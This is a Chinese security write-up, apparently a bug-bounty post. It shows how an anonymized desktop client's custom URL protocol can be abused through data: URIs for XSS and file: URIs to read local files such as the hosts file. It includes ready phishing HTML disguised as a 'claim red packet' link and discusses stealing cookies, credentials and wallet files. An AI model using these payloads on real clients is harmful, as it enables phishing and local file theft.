![cover_image](https://mmbiz.qpic.cn/mmbiz_jpg/l0h9T8I4fFvMPdceUDNib5UHHIkiakaRC7KdFUNhgoppiaVXT41sGzLcQicaUhQOpNx8iaSy1w6Z7uqoLicyz42FbHCg/0?wx_fmt=jpeg)

#  【SRC实战】客户端自定义协议+data协议xss+file协议文件读取

原创  挖个洞先  挖个洞先  [ 挖个洞先 ](javascript:void\(0\);)

_2025年03月24日 18:08_ __ _ _ _ _ _ 北京  _

在小说阅读器读本章

去阅读

** ** ** “  ** 以下漏洞均为实验靶场，如有雷同，纯属巧合  ** ”  ** ** **  

  

  

  

  

01

—

  

  

漏洞证明

  

1、windows10环境，注册表中找到刚安装的客户端注册的自定义协议xxx

计算机\HKEY_CLASSES_ROOT\xxx

![](https://mmbiz.qpic.cn/mmbiz_png/l0h9T8I4fFvMPdceUDNib5UHHIkiakaRC7BybqZvhlOGQTIeFg0EGwds2qr6CzfVjDDFrOe74uYKUoGLgjFO9jgg/640?wx_fmt=png&from=appmsg)

  

2、xxx为协议，open为path，fuzz得到可控url参数，构造data协议payload，写一个钓鱼页面加载href

  * 

    
    
    xxx://open?url=data:text/html,<script>alert(123)</script>

![](https://mmbiz.qpic.cn/mmbiz_png/l0h9T8I4fFvMPdceUDNib5UHHIkiakaRC7jGknEcpBOib5aU51wBWorpqWIvJYZiayc7QNfWMP5ShtiarCocqPTGdJg/640?wx_fmt=png&from=appmsg)

  *   *   *   *   *   *   *   *   *   *   *   *   * 

    
    
    <!DOCTYPE html><html lang="en">  <head>    <meta charset="UTF-8" />    <meta name="viewport" content="width=device-width, initial-scale=1.0" />    <title>Document</title>  </head>  <body>    <a href="xxx://open?url=data:text/html,<script>alert(123)</script>"      >点击领取红包</a    >  </body></html>

  

3、点击客户端触发xss

![](https://mmbiz.qpic.cn/mmbiz_png/l0h9T8I4fFvMPdceUDNib5UHHIkiakaRC7iaXGwbZ1DhvTWqu3pQib1icZlPicF7DicbwiayKQZ0Kz1aKgAG6WRWyMiaic0w/640?wx_fmt=png&from=appmsg)

  

  

4、构造file协议payload

  * 

    
    
    xxx://open?url=file:///C:/Windows/System32/drivers/etc/hosts

![](https://mmbiz.qpic.cn/mmbiz_png/l0h9T8I4fFvMPdceUDNib5UHHIkiakaRC7ADVjK6Y2PkGicYTia1b8YyvAteCRTbI2hjMrv8Mb21Xycic4uibcaqodBw/640?wx_fmt=png&from=appmsg)

  *   *   *   *   *   *   *   *   *   *   *   *   * 

    
    
    <!DOCTYPE html><html lang="en">  <head>    <meta charset="UTF-8" />    <meta name="viewport" content="width=device-width, initial-scale=1.0" />    <title>Document</title>  </head>  <body>    <a href="xxx://open?url=file:///C:/Windows/System32/drivers/etc/hosts"      >点击领取红包</a    >  </body></html>

  

5、点击客户端读取文件

![](https://mmbiz.qpic.cn/mmbiz_png/l0h9T8I4fFvMPdceUDNib5UHHIkiakaRC7gbthsuHN0KnbOfE0LhXYvbFrgiaFbxicauflNxhib8ibrtvkmqic5Xb1Jicg/640?wx_fmt=png&from=appmsg)

  

  

02

—  

漏洞危害

  

  

1、任意脚本注入与远程代码执行（RCE）风险攻击场景
攻击者可构造恶意data:协议URI，通过钓鱼页面诱导用户点击。由于客户端未对url参数进行过滤或编码，浏览器会直接解析并执行注入的JavaScript代码。
1）会话劫持  通过XSS窃取用户Cookie、本地存储的认证令牌或会话ID，劫持用户账户（如企业内网系统、云平台账号）。  2）恶意操作
执行任意前端操作（如伪造转账、删除数据），或通过结合浏览器漏洞（如CVE漏洞）进一步实现远程代码执行（RCE），控制用户操作系统。  3）传播蠕虫
若用户环境存在横向移动条件（如内网信任关系），恶意脚本可自动复制并感染其他主机，形成蠕虫传播。  
2、本地敏感文件泄露（LFI）与信息窃取攻击场景
利用file:协议绕过客户端限制（如xxx://open?url=file:///C:/Windows/System32/drivers/etc/hosts），攻击者可强制客户端读取用户本地文件。
1）系统文件泄露  获取hosts、passwd、shadow等敏感文件，泄露系统配置或用户凭据。  2）用户数据窃取
访问用户文档（如C:\Users\username\Documents）、浏览器配置文件（如Chrome登录凭据、历史记录），或加密钱包文件（如MetaMask、Electrum）。
3）企业资产暴露  在企业环境中，读取共享驱动器文件（如\\\NAS\confidential），窃取商业机密或源代码。  
3、钓鱼攻击与社会工程学利用攻击场景  结合自定义协议与钓鱼页面（如伪装成“红包领取”“系统升级”链接），诱导用户主动触发恶意URI。  1）高可信度欺骗
利用客户端协议（如xxx://）的合法性，绕过用户对陌生域名的警惕性，提升钓鱼成功率。  2）多平台扩散
通过邮件、即时通讯工具（如微信、钉钉）、论坛等渠道传播恶意链接，形成大规模攻击。  3）供应链攻击
若客户端软件为企业内部强制安装的办公工具，攻击者可针对特定行业（如金融、医疗）定制攻击链，造成供应链级安全事件。

  

  

  

  

  

  

  

预览时标签不可点

阅读

修改于









****



****



****





__









